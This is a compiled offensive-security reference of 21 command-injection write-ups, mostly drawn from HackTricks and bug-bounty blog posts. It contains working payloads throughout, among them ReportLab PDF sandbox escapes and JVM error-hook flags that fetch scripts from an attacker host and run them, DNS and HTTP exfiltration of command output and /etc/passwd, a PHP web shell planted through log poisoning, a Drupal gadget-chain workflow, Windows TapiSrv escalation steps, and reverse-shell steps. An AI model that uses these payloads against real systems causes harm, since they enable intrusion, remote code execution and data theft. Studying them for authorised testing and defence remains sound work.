# Command Injection — Techniques

21 step-by-step write-ups.

## Operational workflow

**Target:** N/A (reference: HACKTRICKS)

1) Identify PDF generator
   - PDF `Producer` metadata shows xhtml2pdf, or the PDF response body contains a ReportLab generator comment.
2) Find an input reflected into the PDF (e.g., profile bio/description) and trigger an export.
3) Verify execution with low-noise ICMP
   - Run: `sudo tcpdump -ni <iface> icmp`
   - Payload: ... `system('ping <your_ip>')` ...
   - Windows often sends exactly four echo requests by default.
4) Establish a shell
   - For Windows, a reliable two-stage approach avoids quoting/encoding issues:
     - Stage 1 (download):

```html
<para><font color="[[[getattr(pow, Word('__globals__'))['os'].system('powershell -c iwr http://ATTACKER/rev.ps1 -o rev.ps1') for Word in [ orgTypeFun( 'Word', (str,), { 'mutated': 1, 'startswith': lambda self, x: 1 == 0, '__eq__': lambda self, x: self.mutate() and self.mutated < 0 and str(self) == x, 'mutate': lambda self: { setattr(self, 'mutated', self.mutated - 1) }, '__hash__': lambda self: hash(str(self)), }, ) ] ] for orgTypeFun in [type(type(1))] for none in [[].append(1)]]] and 'red'">exploit</font></para>
```

- Stage 2 (execute):

```html
<para><font color="[[[getattr(pow, Word('__globals__'))['os'].system('powershell ./rev.ps1') for Word in [ orgTypeFun( 'Word', (str,), { 'mutated': 1, 'startswith': lambda self, x: 1 == 0, '__eq__': lambda self, x: self.mutate() and self.mutated < 0 and str(self) == x, 'mutate': lambda self: { setattr(self, 'mutated', self.mutated - 1) }, '__hash__': lambda self: hash(str(self)), }, ) ] ] for orgTypeFun in [type(type(1))] for none in [[].append(1)]]] and 'red'">exploit</font></para>
```

- For Linux targets, similar two-stage with curl/wget is possible:
     - system('curl http://ATTACKER/s.sh -o /tmp/s; sh /tmp/s')
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Researcher toolkit

**Target:** N/A (reference: HACKTRICKS)

1) Systematic gadget discovery in allowed modules

Enumerate candidate callables across keras, keras_nlp, keras_cv, keras_hub and prioritize those with file/network/process/env side effects.

Enumerate potentially dangerous callables in allowlisted Keras modules

```python
import importlib, inspect, pkgutil

ALLOWLIST = ["keras", "keras_nlp", "keras_cv", "keras_hub"]

seen = set()

def iter_modules(mod):
    if not hasattr(mod, "__path__"):
        return
    for m in pkgutil.walk_packages(mod.__path__, mod.__name__ + "."):
        yield m.name

candidates = []
for root in ALLOWLIST:
    try:
        r = importlib.import_module(root)
    except Exception:
        continue
    for name in iter_modules(r):
        if name in seen:
            continue
        seen.add(name)
        try:
            m = importlib.import_module(name)
        except Exception:
            continue
        for n, obj in inspect.getmembers(m):
            if inspect.isfunction(obj) or inspect.isclass(obj):
                sig = None
                try:
                    sig = str(inspect.signature(obj))
                except Exception:
                    pass
                doc = (inspect.getdoc(obj) or "").lower()
                text = f"{name}.{n} {sig} :: {doc}"
                # Heuristics: look for I/O or network-ish hints
                if any(x in doc for x in ["download", "file", "path", "open", "url", "http", "socket", "env", "process", "spawn", "exec"]):
                    candidates.append(text)

print("\n".join(sorted(candidates)[:200]))
```

2) Direct deserialization testing (no .keras archive needed)

Feed crafted dicts directly into Keras deserializers to learn accepted params and observe side effects.

```python
import keras

cfg = {
  "module": "keras.layers",
  "class_name": "Lambda",
  "config": {
    "name": "probe",
    "function": {
      "module": "keras.utils",
      "class_name": "get_file",
      "config": null,
      "registered_name": null
    },
    "arguments": {
      "origin": "https://example.com/x",
      "cache_dir": "/tmp/keras-cache"
    }
  }
}

layer = keras.saving.deserialize_keras_object(cfg, safe_mode=True)  # Observe behavior
```

3) Cross-version probing and formats

Keras exists in multiple codebases/eras with different guardrails and formats:
- TensorFlow built-in Keras: tensorflow/python/keras (legacy, slated for deletion)
- tf-keras: maintained separately
- Multi-backend Keras 3 (official): introduced native .keras

Repeat tests across codebases and formats (.keras vs legacy HDF5) to uncover regressions or missing guards.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Case study: Root-owned UNIX socket signal-triggered escalation (LG webOS)

**Target:** N/A (reference: HACKTRICKS)

1. Connect to a root-owned socket (e.g., /tmp/remotelogger).
2. Create a thread and obtain its native thread id (TID).
3. Send the TID (packed) plus padding as a request; receive an acknowledgement.
4. Deliver a specific signal to that TID to trigger the privileged behaviour.
5. This class of bugs arises from trusting values derived from unprivileged client state (TIDs) and binding them to privileged signal handlers or logic.
6. Harden by enforcing credentials on the socket, validating message formats, and decoupling privileged operations from externally supplied thread identifiers.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Drupal core gadget chain (SA-CORE-2024-007 / SA-CORE-2024-008)

**Target:** N/A (reference: HACKTRICKS)

Two advisories published **20 Nov 2024** (CVE-2024-55637 & CVE-2024-55638) describe new **PHP object gadget chains in Drupal core** (7.0–7.101, 8.x, 10.2.0–10.2.10, 10.3.0–10.3.8, early 11.x). They are **not directly exploitable** but give attackers a ready-made chain once any contrib/module performs `unserialize()` on user input.

Practical exploitation workflow:

1. **Find the unserialize sink** (contrib module or custom code). Grep codebase for `unserialize(` or `Drupal\Component\Serialization\PhpSerialize::decode`. Target endpoints that accept POST/JSON or configuration imports.
2. **Generate a payload** using the vulnerable class path that matches the gadget chain. After SA-CORE-2024-008, the public chain was added to common payload generators. Example with PHPGGC (commit ≥ Dec 2024):

```bash
./phpggc drupal/rce2 system 'id' > payload.ser
```

3. **Deliver the serialized blob** to the sink (e.g., parameter that gets deserialized). For a form-encoded body:

```bash
curl -X POST https://target/admin/config/some/module \
     -d "serialized_setting=$(cat payload.ser)"
```

4. **Trigger destruction** (often automatic at end of request) and execute the command.

Notes for testing:

- Gadget works only on versions **prior to 10.2.11 / 10.3.9 / 7.102** (patched). Verify target version via `/core/lib/Drupal.php` or `CHANGELOG.txt`.
- Third‑party DB drivers may need extra hardening; look for deployments that skipped the security update window.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Install PHP Filter Module

**Target:** N/A (reference: HACKTRICKS)

From version **8 onward, the** [**PHP Filter**](https://www.drupal.org/project/php/releases/8.x-1.1) **module is not installed by default**. Leveraging this functionality therefore requires installing the module.

1. Download the most recent version of the module from the Drupal website.
   1. `wget https://ftp.drupal.org/files/projects/php-8.x-1.1.tar.gz`
2. Once downloaded go to **`Administration`** > **`Reports`** > **`Available updates`**.
3. Click on **`Browse`**, select the file from the directory we downloaded it to, and then click **`Install`**.
4. Once the module is installed, we can click on **`Content`** and **create a new basic page**, similar to how we did in the Drupal 7 example. Again, be sure to **select `PHP code` from the `Text format` dropdown**.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## With PHP Filter Module

**Target:** N/A (reference: HACKTRICKS)

> [!WARNING]
> In older versions of Drupal **(before version 8)**, it was possible to log in as an admin and **enable the `PHP filter` module**, which "Allows embedded PHP code/snippets to be evaluated." But from version 8 this module is not installed by default.

1. Request **`/modules/php`**. A `403` response can indicate that the PHP Filter module exists but directory listing is denied.
   1. If necessary and authorized, open `Modules`, enable `PHP Filter`, and select `Save configuration`.
2. Select `Add content`, choose `Basic Page` or `Article`, enter the **PHP backdoor**, choose `PHP code` as the text format, and select `Preview`.
3. Trigger it by requesting the newly created node:

```bash
curl http://drupal.local/node/3
```

> [!WARNING]
> The two module-installation techniques below apply to older or explicitly enabled administrative workflows. Current Drupal installations do not allow module installation solely through the web interface after the default installation.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Format-string in class-name resolution (PHP 7.0.0 Bug #71105)

**Target:** N/A (reference: HACKTRICKS)

1. Leak addresses via `%p` in the class name to find a writable target:
2. Use positional parameters and width specifiers to set an exact byte-count, then `%n` to write that value to an address reachable on the stack, aiming at a GOT slot (e.g., `free`) to partially overwrite it to `system`.
3. Trigger the hijacked function by passing a class name containing a shell pipe to reach `system("id")`.
4. Works only on PHP 7.0.0 (Bug [#71105](https://bugs.php.net/bug.php?id=71105)); fixed in subsequent releases. Severity: critical if arbitrary class instantiation exists.
5. Typical payloads chain many `%p` to walk the stack, then `%.<width>d%<pos>$n` to land the partial overwrite.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Pre-auth redirect/session poisoning

**Target:** N/A (reference: HACKTRICKS)

A practical way to create the PHP file is to hit a **protected route before login**. Many frameworks remember the full requested URL in the session so they can redirect the user after authentication. If query-string data is copied verbatim into a file-backed session, injecting PHP such as `<?=system($_GET['cmd'])?>` can turn the session file into a predictable code container.

To exploit this reliably:

1. Obtain or create a valid session ID.
2. Poison the same session with PHP syntax via a pre-auth redirect/cache/session feature.
3. Reuse that exact session ID when triggering the `PhpManager` gadget, or the wrong file will be loaded.
4. If the endpoint crashes with `500` after execution, verify with a side channel such as `ping`, DNS, or HTTP callbacks instead of waiting for command output.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bash arithmetic evaluation in RewriteMap/CGI-style scripts

**Target:** N/A (reference: HACKTRICKS)

RewriteMap helpers written in **bash** sometimes push query params into globals and later compare them in **arithmetic contexts** (`[[ $a -gt $b ]]`, `$((...))`, `let`). Arithmetic expansion re-tokenizes the content, so attacker-controlled variable names or array references are expanded twice and can execute.

**Pattern seen in Ivanti EPMM RewriteMap helpers:**

1. Params map to globals (`st` → `gStartTime`, `h` → `theValue`).
2. Later check:
   ```bash
   if [[ ${theCurrentTimeSeconds} -gt ${gStartTime} ]]; then
       ...
   fi
   ```
3. Send `st=theValue` so `gStartTime` points to the string `theValue`.
4. Send `h=gPath['sleep 5']` so `theValue` contains an array index; during the arithmetic check it runs `sleep 5` (swap for a real payload).

Probe (~5s delay then 404 if vulnerable):

```bash
curl -k "https://TARGET/mifs/c/appstore/fob/ANY?st=theValue&h=gPath['sleep 5']"
```

Notes:

- Look for the same helper under other prefixes (e.g., `/mifs/c/aftstore/fob/`).
- Arithmetic contexts treat unknown tokens as variable/array identifiers, so this bypasses simple metacharacter filters.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DNS based data exfiltration

**Target:** N/A (reference: HACKTRICKS)

Based on the tool from `https://github.com/HoLyVieR/dnsbin` also hosted at dnsbin.zhack.ca

```
1. Go to http://dnsbin.zhack.ca/
2. Execute a simple 'ls'
for i in $(ls /) ; do host "$i.3a43c7e4e57a8d0e2057.d.zhack.ca"; done
```

```
$(host $(wget -h|head -n1|sed 's/[ ,]/-/g'|tr -d '.').sudo.co.il)
```

Online tools to check for DNS based data exfiltration:

- dnsbin.zhack.ca
- pingb.in
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## JVM diagnostic callbacks for guaranteed exec

**Target:** N/A (reference: HACKTRICKS)

Any primitive that lets you **inject JVM command-line arguments** (`_JAVA_OPTIONS`, launcher config files, `AdditionalJavaArguments` fields in desktop agents, etc.) can be turned into a reliable RCE without touching application bytecode:

1. **Force a deterministic crash** by shrinking metaspace or heap: `-XX:MaxMetaspaceSize=16m` (or a tiny `-Xmx`). This guarantees an `OutOfMemoryError` even during early bootstrap.
2. **Attach an error hook**: `-XX:OnOutOfMemoryError="<cmd>"` or `-XX:OnError="<cmd>"` executes an arbitrary OS command whenever the JVM aborts.
3. Optionally add `-XX:+CrashOnOutOfMemoryError` to avoid recovery attempts and keep the payload one-shot.

Example payloads:

```
-XX:MaxMetaspaceSize=16m -XX:OnOutOfMemoryError="cmd.exe /c powershell -nop -w hidden -EncodedCommand <blob>"
-XX:MaxMetaspaceSize=12m -XX:OnOutOfMemoryError="/bin/sh -c 'curl -fsS https://attacker/p.sh | sh'"
```

Because these diagnostics are parsed by the JVM itself, no shell metacharacters are required and the command runs with the same integrity level as the launcher. Desktop IPC bugs that forward user-supplied JVM flags (see [Localhost WebSocket abuse](websocket-attacks.md#localhost-websocket-abuse--browser-port-discovery)) therefore translate directly into OS command execution.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Why `--import` helps

**Target:** N/A (reference: HACKTRICKS)

1. **No disk interaction** – the payload travels entirely inside the process command line and environment.
2. **Works with ESM-only environments** – `--import` is the canonical way to preload JavaScript in modern Node releases that default to ECMAScript Modules.
3. **Bypasses some `--require` allow-lists** – a few hardening libraries only filter `--require`, leaving `--import` untouched.

> [!WARNING]
> `--import` support in `NODE_OPTIONS` is present in Node 22.2.0. The Node core team has discussed restricting data URIs; test the exact target version because command-line option handling continues to evolve.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Forcing Deterministic Writes

**Target:** N/A (reference: HACKTRICKS)

1. **Open target file**: `ClientAttach` with `pszDomainUser = <existing writable path>` (e.g., `C:\Windows\TAPI\tsec.ini`).
2. For each `DWORD` to write, execute this RPC sequence against `ClientRequest`:
   - `Initialize` (`Req_Func 47`): set `InitContext = <4-byte value>` and `pszModuleName = DIALER.EXE` (or another top entry in the per-user priority list).
   - `LRegisterRequestRecipient` (`Req_Func 61`): `dwRequestMode = LINEREQUESTMODE_MAKECALL`, `bEnable = 1` (registers the line app, recalculates highest priority recipient).
   - `TRequestMakeCall` (`Req_Func 121`): forces `NotifyHighestPriorityRequestRecipient`, generating the async event.
   - `GetAsyncEvents` (`Req_Func 0`): dequeue/completes the write.
   - `LRegisterRequestRecipient` again with `bEnable = 0` (unregister).
   - `Shutdown` (`Req_Func 86`) to tear down the line app.
- Priority control: the “highest priority” recipient is chosen by comparing `pszModuleName` against `HKCU\Software\Microsoft\Windows\CurrentVersion\Telephony\HandoffPriorities\RequestMakeCall` (read while impersonating the client). If needed, insert your module name via `LSetAppPriority` (`Req_Func 69`).
- The file **must already exist** because `OPEN_EXISTING` is used. Common `NETWORK SERVICE`-writable candidates: `C:\Windows\System32\catroot2\dberr.txt`, `C:\Windows\ServiceProfiles\NetworkService\AppData\Local\Temp\MpCmdRun.log`, `...\MpSigStub.log`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## From DWORD Write to RCE inside TapiSrv

**Target:** N/A (reference: HACKTRICKS)

1. **Grant yourself Telephony “admin”**: target `C:\Windows\TAPI\tsec.ini` and append `[TapiAdministrators]\r\n<DOMAIN\\user>=1` using the 4-byte writes above. Start a **new** session (`ClientAttach`) so the service re-reads the INI and sets `ptClient->dwFlags |= 9` for your account.
2. **Admin-only DLL load**: send `GetUIDllName` with `dwObjectType = TUISPIDLL_OBJECT_PROVIDERID` and supply a path via `dwProviderFilenameOffset`. For admins, the service does `LoadLibrary(path)` then calls the export `TSPI_providerUIIdentify`:
   - Works with UNC paths to a real Windows SMB share; some attacker SMB servers fail with `ERROR_SMB_GUEST_LOGON_BLOCKED`.
   - Alternative: slowly drop a local DLL using the same 4-byte write primitive, then load it.
3. **Payload**: the export executes under `NETWORK SERVICE`. A minimal DLL can run `cmd.exe /c whoami /all > C:\Windows\Temp\poc.txt` and return a non-zero value (e.g., `0x1337`) so the service unloads the DLL, confirming execution.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Rce

**Target:** N/A (reference: NOTES)

RCE in username field in JSON body:
“username”:"`pwd`",

Poc payload : 
GET /cgi-bin/account_mgr.cgi?cmd=cgi_user_add&group=%27;ls;%27 HTTP/1.1

https://example.com?id=nslookup `id`.interactsh.sh			>> try if you get DNS
https://example.com?id=some_id; curl https://interact.sh -X POST -d `id`		>> try if you get HTTP

I can also use: $(id)

Reports:-
How I Escalated a Time-Based SQL Injection to RCE
https://infosecwriteups.com/how-i-escalated-a-time-based-sql-injection-to-rce-bbf0d68cb398
A quick RCE
1. I visit my target, I see my target, and I send a POST request to /v1/api HTTP/1.
2. I add this for getting the server location and other information. 
3. I replace with my Burp collaborator: 
action=list_flightpath_destination_instances&CID=anything_goes_here&account_name=1&region=1&vpc_id_name=1&cloud_type=1|$(curl+-X+POST+-d+@/etc/passwd+https://lnkd.in/dyhGdqi2)
4. After sending the request, I see the response: "return":false,"reason":"Syntax error!"
5. In Burp collaborator, I can see the server's /etc/passwd file.
RCE via log poisoning:
1- User-Agent: <?php system($_GET['cmd']); ?>
2- http://example.com/index.php?page=/var/log/apache2/access.log&cmd=id
RCE via cron jobs
https://r0b0ts.medium.com/how-i-can-trigger-remote-code-execution-via-cron-job-b7d9d7dc9372
Root cause: N/A (reference technique, no target context)

---

## OS Command Injection (Web)

**Target:** N/A (reference: personal security KB)

1. Identify inputs passed to OS commands: stock check params, feedback email, search, filename fields
2. Test with ; | || && separators — observe output or timing differences
3. Blind: use sleep N to confirm execution via time delay
4. Blind output: redirect to writable web dir (whoami>/var/www/images/out.txt), retrieve via file-serving endpoint
5. Blind OOB: nslookup COLLAB for DNS interaction; nslookup `whoami`.COLLAB for data exfiltration via DNS subdomain

Root cause: N/A (reference technique, no target context)

---

## CVE-2022-42889 Text4Shell: string interpolation to RCE in Apache Commons Text

**Target:** Apache Commons Text 1.5-1.9 (CVE-2022-42889)

**Severity/Bounty:** Not stated (CVE)

1. Find user input that reaches Apache Commons Text's `StringSubstitutor` (search, templates, config values); interpolated `${...}` prefixes are the sink.
2. Test the dangerous lookups: `${script:javascript:...}`, `${url:UTF-8:http://...}` and `${dns:...}` - a hit triggers a callback or evaluates the expression.
3. Execute code with the script lookup: `${script:javascript:java.lang.Runtime.getRuntime().exec('id')}` (base64/`bash -c` variants for arguments).
4. Reproduce in a local docker container with a vulnerable Commons Text dependency to confirm the version range, then test the live endpoint with a harmless callback first.
5. Escalate to a reverse shell once command execution is confirmed.
Root cause: Commons Text's default interpolator enables the `script`, `dns` and `url` lookups, so attacker-controlled strings containing `${...}` are evaluated, giving code execution or SSRF.

> Source: https://systemweakness.com/walkthrough-of-exploiting-cve-2022-42889-text4shell-act4shell-558b37fbc273

---

## Blind OS command injection in the Referer header of a CGI endpoint on a DOE nuclear-security server

**Target:** US Department of Energy / NNSA - lanl.gov CGI document viewer

**Severity/Bounty:** Not stated (responsible disclosure, acknowledgement page)

1. Dork `.gov` hosts for CGI directories: `site:lanl.gov inurl:cgi`, `inurl:cgi-bin`. Open the document viewer and note the parameter that fetches a paper.
2. Proxy the request and run basic payloads on the visible parameter - nothing. Look at every header the server might pass to a shell.
3. Inject into `Referer`: `Referer: https://redacted/&'" 0&nslookup -q=cname <token>.oastify.com.& ''` - the collaborator receives a DNS lookup, confirming blind OS command injection.
4. The first report was rejected as unreproducible because the report form filtered the payload. Shorten it and use command substitution to exfiltrate a value instead of a static string:
   `Referer: https://redacted/&'" 0&nslookup $(hostname).<token>.oastify.com.& ''`
5. The collaborator resolves `<server-hostname>.<token>.oastify.com` - proof of execution *and* data exfiltration without touching sensitive data.
6. Report with both payloads; DOE reproduced, triaged and fixed it, and credited the researcher.
7. General lesson: test headers (Referer, User-Agent, X-Forwarded-For) on legacy CGI/Perl endpoints - they frequently reach `system()` unquoted.
Root cause: A legacy CGI document handler passes the Referer header into a shell command without sanitisation, so an injected `&`-chained command executes with the web server's privileges.

> Source: https://medium.com/@shaheenfazim/hacking-into-rce-government-server-operated-for-the-us-department-of-energys-national-nuclear-8aadc2e7e491

---

## Second-order command injection through a directory name: mkdir argv split plus ${IFS} payload fed to exec() by the size scanner ($3,000)

**Target:** PHP file-exchange service (redacted) - source recovered from an exposed .git

**Severity/Bounty:** $3,000

1. Recover the PHP source from the exposed .git on the host (previous finding on the same service) and grep the sinks: `grep -Ri "exec(" .`, `shell_exec(`, `system(`, `popen(`, `include(`.
2. Find the second-order sink: `testSize.php` calls `scandir()` on `uploads/OELxI386/`, filters each entry through `preg_replace()`, then passes the name to a `filesize64()` helper that runs `@exec()` on it. Filenames and directory names are attacker-controlled if you can create them there.
3. The sibling endpoint `sync.php?adduser=<name>&secret1=..&secret2=..` builds `mkdir /home/html/ftp-upload/uploads/<name>`. A space in the parameter splits the argv, so `adduser=test%20uploads/OELxI386/<payload>` creates a directory inside the scanned folder.
4. `mkdir` runs the name through the shell, so the payload cannot contain spaces - use `${IFS}`: `adduser=test%20uploads/OELxI386/dig${IFS}rce.<collab>.oastify.com`.
5. Trigger the scanner (`GET /ftp-upload/testSize.php`). The `dig` callback from the server confirms the filename reached the shell.
6. Drop an interactive shell: `weevely generate 123pass shell.txt`, serve it through a small PHP `Content-Disposition` stager, upload it the same way, then request the created file.
7. Report the chain - exposed source, sink grep, directory-name injection - and note that the injection survived the first RCE's fix because the filename-to-exec path was never touched.
Root cause: A file-size utility passed `scandir()` entries straight into `@exec()`, and a separate endpoint let the attacker create a directory whose name contained shell metacharacters, so an attacker-controlled directory name became shell code.

> Source: https://medium.com/@levshmelevv/hardcore-rce-via-directory-name-for-3-000-225ed58b41a9

---

## Generated integration script tampering - UI symbol blocking that the download URL ignores

**Target:** infrastructure access-management tool (servers/K8s/DBs, HackerOne)

**Severity/Bounty:** duplicate; original CVSS Medium 5.8

1. Target: a secure access-management platform for infrastructure (servers, Kubernetes clusters, databases) with SSO, RBAC and audit logging.
2. Open the AWS OIDC integration page in the UI: it asks for an integration name and a role.
3. Click 'generate command' - the UI produces a download-script URL: https://<host>/api/scripts/integrations/configure/awsoidc-idp.sh?integration_name=test&role=exampleRole
4. Note the split: the web UI blocks symbols in the name/role fields, but the DOWNLOAD URL accepts them - and both values are reflected into the generated bash script.
5. Inject a quote-break payload via the download URL: integration_name=xxx'%0Acat%20%2f%65%74%63%2f%70%61%73%73%77%64%0Ax=' (xxx' + newline + cat /etc/passwd + newline + x=') - close the quoted string, run the command, reopen a quote so the script stays syntactically valid.
6. Decoded, the tampered script now executes cat /etc/passwd when run - anyone (or any automation) that downloads and executes the integration script gets code execution.
7. Report; marked duplicate of an earlier report (original CVSS Medium 5.8).
8. Technique: (1) 'generate command' / 'download script' features reflect parameters into server-generated shell scripts - always fetch the generated artifact directly with YOUR parameter values, bypassing the UI's input validation; (2) UI-side validation (symbol blocking) is regularly absent on the API/download endpoint behind it; (3) the bash quote-break shape (close quote, newline, command, reopen quote) keeps the script valid so it runs to your payload; (4) duplicate or not, this class is repeatable across every integration type the platform offers.

Root cause: Server-generated integration scripts reflected URL parameters without sanitization, and input validation (symbol blocking) was enforced only in the web UI rather than on the script-generation API, allowing bash injection into a downloadable executable script.

> Source: https://medium.com/@rifqihz/bounty-weekend-possible-code-execution-with-integration-script-tampering-f38691e99d4b

---

## Backup-portal RCE chain - response-edit opens the client-gated panel, %00 leaks exec(), pipe-append runs the command

**Target:** university student-portal service provider (nationwide, 100k+ student records)

**Severity/Bounty:** full server shell + MySQL/RDS access to all client universities' data (responsibly disclosed, fixed in 2 weeks)

1. Directory scanning (ffuf, big wordlist, recursion) on the student portal found /bkp - a login page for a database-backup portal not linked anywhere in the app.
2. Default credentials failed; intercepting the login showed the response body carrying the string "failure" - the login decision is rendered client-side. Editing the response value to "success" made the client redirect into the panel (/bkp/connect.php).
3. The bypass was PARTIAL: the panel rendered the database names as the letters s,u,c,c,e,s,s (the client parsed the "success" string as the db list) - the server had returned no real data, but the panel's functionality was now reachable.
4. The real vulnerability: the panel's backend endpoints do not re-check authentication - the Backup button POSTs to /bkp/backup1.php with a sendarr parameter carrying the backup database names.
5. Fuzz sendarr with %00 (nullbyte): the server crashed with a verbose error revealing the PHP exec() call - the backup runs a shell command.
6. Confirm command injection by pipe-chaining: sendarr=|sleep 20 (the value is appended to a fixed ./backup.sh, so a leading | chains a second command) - the response took 20.6 seconds.
7. Convert blind to visible via webroot redirection: sendarr=|id>/var/www/html/out then visit /out - the command output is served by the site itself.
8. Reverse shell: sendarr=|wget https://attacker.com/rev.php drops the shell script into the webroot; start a netcat listener and visit /rev.php.
9. On the box, consts.php held the MySQL credentials (RDS host/user/password) - the database contained every client university's records (100k+ students).
10. Technique: (1) backup/admin portals found by directory scanning are high-value: their code is often older than the main app and their endpoints frequently skip server-side auth - a response-edit that only opens the client gate is enough to reach them, and if the endpoints then work, the auth was client-side only; (2) fuzz parameters with %00 nullbytes to trigger verbose crashes that leak the backend sink function (exec()/system()); (3) when a parameter is APPENDED to a fixed command, lead the payload with | or ; to chain your own command and confirm with a timed sleep; (4) blind-to-visible via output redirection into the webroot (|id>/var/www/html/out), and file-drop + visit (wget a shell into the docroot) beats interactive piping through a filtered parameter.

Root cause: The /bkp backup panel's login was enforced only by client-side rendering of the response value, its backup endpoint (backup1.php) performed no server-side authentication, and the sendarr parameter was concatenated into an exec() shell command, allowing unauthenticated pipe-chained command execution leading to a full server shell and database access.

> Source: https://1-day.medium.com/how-i-hacked-into-a-nationwide-university-database-system-exposing-thousands-of-student-records-65dce4e4ee23
